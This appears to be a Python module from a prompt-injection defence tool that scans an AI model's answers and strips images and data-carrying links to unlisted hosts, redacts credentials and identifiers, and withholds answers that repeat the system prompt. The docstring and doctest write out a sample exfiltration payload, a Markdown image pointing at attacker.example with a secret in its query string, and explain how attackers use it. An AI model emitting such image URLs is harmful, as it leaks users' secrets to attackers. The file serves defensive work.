"""Output guard: stop the model's answer from leaking data on its way out.

Four checks on the assistant's text:

* **Images** (Markdown ``![..](url)``, reference definitions ``[id]: url``
  and HTML ``<img src>``) whose host is not allowed. A client that renders
  Markdown loads the image without a click, so an attacker who gets the
  model to write ``![x](https://attacker.example/p.png?d=<secret>)`` receives
  the secret. ``unlisted_image`` removes the image.
* **Links** (Markdown ``[text](url)`` and bare URLs) to a host that is not
  allowed *and* that carry a query string or fragment, which can hold data.
  A plain link to a page is left alone, so the model can still cite
  sources. ``unlisted_link`` keeps the link text and drops the URL.
* **Sensitive data**: credentials and payment card, IBAN and US social
  security numbers. ``sensitive_data`` redacts them.
* **System prompt leak**: the answer repeats :data:`LEAK_MIN_SHINGLES` or
  more five-word runs of the system prompt (or all of a short one).
  ``prompt_leak`` withholds the answer.

A host is allowed if it is in the registry's ``output.allowed_domains`` (or
a subdomain of one) or appears in a trusted message, so a URL the user
pasted still works. The policy's ``output`` rules give each finding its
action; the guard returns the text with every ``sanitize`` edit applied.
ADR 0017 records the design.

Example:
    >>> from shield.core.policy import OutputRules
    >>> guard = OutputGuard(OutputRules())
    >>> result = guard.inspect("![s](https://attacker.example/p.png?d=1) Done.", OutputContext())
    >>> result.text
    '[image removed by InjectionShield] Done.'
"""

from __future__ import annotations

import json
import re
from dataclasses import dataclass, field
from urllib.parse import urlsplit

from shield.core.aggregator import Finding
from shield.core.policy import OutputRules
from shield.core.tool_registry import domain_allowed
from shield.core.types import Action, Label, Layer, Verdict
from shield.layers.sensitive import IDENTIFIER_KINDS, find_personal_data, find_secrets
from shield.layers.taint import shingles, url_host

LEAK_MIN_SHINGLES = 8
"""Five-word runs of the system prompt an answer may not repeat (about twelve
words verbatim)."""

LEAK_MIN_PROMPT_SHINGLES = 3
"""System prompts shorter than this many five-word runs (seven words) are
too generic to tell a leak from a coincidence, and are not checked."""

MAX_GUARD_CHARS = 200_000
"""Longest answer inspected; longer answers are withheld by the proxy's
response size limit before they get here."""

IMAGE_REMOVED = "[image removed by InjectionShield]"
LINK_REMOVED = "[link removed by InjectionShield]"

_URL = r"(?P<url>[^\s)<>\"']{1,2048})"
_MD_IMAGE = re.compile(
    r"!\[(?P<text>[^\]\n]{0,500})\]\(\s*<?" + _URL + r">?(?:\s+\"[^\"\n]{0,200}\")?\s*\)"
)
_MD_LINK = re.compile(
    r"(?<!!)\[(?P<text>[^\]\n]{0,500})\]\(\s*<?" + _URL + r">?(?:\s+\"[^\"\n]{0,200}\")?\s*\)"
)
_REF_DEF = re.compile(
    r"^[ ]{0,3}\[(?P<text>[^\]\n]{1,200})\]:[ \t]*<?" + _URL + r">?.*$", re.MULTILINE
)
_HTML_IMG = re.compile(
    r"<img\b[^>]{0,1000}?\bsrc\s*=\s*[\"']?" + _URL + r"[^>]{0,1000}>", re.IGNORECASE
)
_BARE_URL = re.compile(r"\bhttps?://[^\s<>\"'`)\]]{1,2048}", re.IGNORECASE)


@dataclass(frozen=True, slots=True)
class OutputContext:
    """What the guard knows about the conversation.

    Attributes:
        allowed_domains: Domains from the registry's ``output`` section.
        trusted_domains: Domains named in trusted messages.
        system_prompt: The trusted system messages, joined.
    """

    allowed_domains: tuple[str, ...] = ()
    trusted_domains: frozenset[str] = frozenset()
    system_prompt: str = ""

    def allows(self, url: str) -> bool:
        """Whether ``url`` may appear: relative, allowlisted or trusted host."""
        host = url_host(url)
        if host is None:
            try:
                return not urlsplit(url).scheme
            except ValueError:
                return False
        return domain_allowed(host, self.allowed_domains) or host in self.trusted_domains


@dataclass(frozen=True, slots=True)
class GuardResult:
    """What the guard found and the answer with ``sanitize`` edits applied.

    Attributes:
        text: The answer after every finding whose action is ``sanitize``.
        findings: Every finding, in the order the checks ran.
    """

    text: str
    findings: tuple[Finding, ...]


@dataclass(frozen=True, slots=True)
class _Link:
    start: int
    end: int
    url: str
    replacement: str


@dataclass
class _Edits:
    findings: list[Finding] = field(default_factory=list)
    spans: list[tuple[int, int, str]] = field(default_factory=list)

    def add(self, finding: Finding, span: tuple[int, int, str] | None) -> None:
        self.findings.append(finding)
        if span is not None and finding.action is Action.SANITIZE:
            self.spans.append(span)

    def apply(self, text: str) -> str:
        out: list[str] = []
        cursor = 0
        for start, end, replacement in sorted(self.spans):
            if start < cursor:
                continue
            out += [text[cursor:start], replacement]
            cursor = end
        return "".join([*out, text[cursor:]])


def _carries_data(url: str) -> bool:
    try:
        parts = urlsplit(url)
    except ValueError:
        return True
    return bool(parts.query or parts.fragment)


class OutputGuard:
    """Inspect and sanitize model answers.

    Args:
        rules: The policy's actions for each kind of finding.
    """

    def __init__(self, rules: OutputRules) -> None:
        """Store the rules."""
        self._rules = rules

    def inspect(self, text: str, context: OutputContext) -> GuardResult:
        """Check one answer.

        Args:
            text: The assistant's text.
            context: Allowed domains and the system prompt.

        Returns:
            The findings and the sanitized text.
        """
        text = text[:MAX_GUARD_CHARS]
        edits = _Edits()
        self._images(text, context, edits)
        self._links(text, context, edits)
        cleaned = edits.apply(text)
        sensitive = self._sensitive(cleaned)
        leak = self._leak(text, context.system_prompt)
        findings = [*edits.findings, *sensitive.findings, *leak]
        return GuardResult(sensitive.apply(cleaned), tuple(findings))

    def _finding(self, label: Label, action: Action, reason: str) -> Finding:
        verdict = Verdict(score=1.0, label=label, reasons=(reason,), layer=Layer.OUTPUT_GUARD)
        return Finding(verdict, action)

    def _images(self, text: str, context: OutputContext, edits: _Edits) -> None:
        for pattern in (_MD_IMAGE, _REF_DEF, _HTML_IMG):
            for match in pattern.finditer(text):
                url = match.group("url")
                if context.allows(url):
                    continue
                host = json.dumps(url_host(url) or url[:80])
                reason = f"OUT-IMAGE image or link target from unlisted domain {host}"
                finding = self._finding(Label.EXFILTRATION, self._rules.unlisted_image, reason)
                edits.add(finding, (match.start(), match.end(), IMAGE_REMOVED))

    def _links(self, text: str, context: OutputContext, edits: _Edits) -> None:
        taken = [(s, e) for s, e, _ in edits.spans]
        for match in _MD_LINK.finditer(text):
            link = _Link(match.start(), match.end(), match.group("url"), match.group("text"))
            self._link(link, context, edits)
            taken.append((match.start(), match.end()))
        for match in _BARE_URL.finditer(text):
            if any(s <= match.start() < e for s, e in taken):
                continue
            url = match.group().rstrip(".,;:!?")
            self._link(
                _Link(match.start(), match.start() + len(url), url, LINK_REMOVED), context, edits
            )

    def _link(self, link: _Link, context: OutputContext, edits: _Edits) -> None:
        if context.allows(link.url) or not _carries_data(link.url):
            return
        host = json.dumps(url_host(link.url) or link.url[:80])
        reason = f"OUT-LINK link to unlisted domain {host} carries a query string or fragment"
        finding = self._finding(Label.EXFILTRATION, self._rules.unlisted_link, reason)
        edits.add(finding, (link.start, link.end, link.replacement))

    def _sensitive(self, text: str) -> _Edits:
        edits = _Edits()
        found = find_secrets(text) + [
            f for f in find_personal_data(text) if f.kind in IDENTIFIER_KINDS
        ]
        for item in sorted(found, key=lambda f: (f.start, f.end)):
            reason = f"OUT-SENSITIVE answer contains a {item.kind} ({item.detail})"
            finding = self._finding(Label.SENSITIVE_DATA, self._rules.sensitive_data, reason)
            edits.add(finding, (item.start, item.end, f"[REDACTED:{item.kind}]"))
        return edits

    def _leak(self, text: str, system_prompt: str) -> list[Finding]:
        prompt = shingles(system_prompt)
        if len(prompt) < LEAK_MIN_PROMPT_SHINGLES:
            return []
        hits = len(shingles(text) & prompt)
        if hits < min(LEAK_MIN_SHINGLES, len(prompt)):
            return []
        reason = f"OUT-PROMPT-LEAK answer repeats {hits} five-word runs of the system prompt"
        return [self._finding(Label.SENSITIVE_DATA, self._rules.prompt_leak, reason)]


__all__ = [
    "IMAGE_REMOVED",
    "LEAK_MIN_PROMPT_SHINGLES",
    "LEAK_MIN_SHINGLES",
    "LINK_REMOVED",
    "GuardResult",
    "OutputContext",
    "OutputGuard",
]
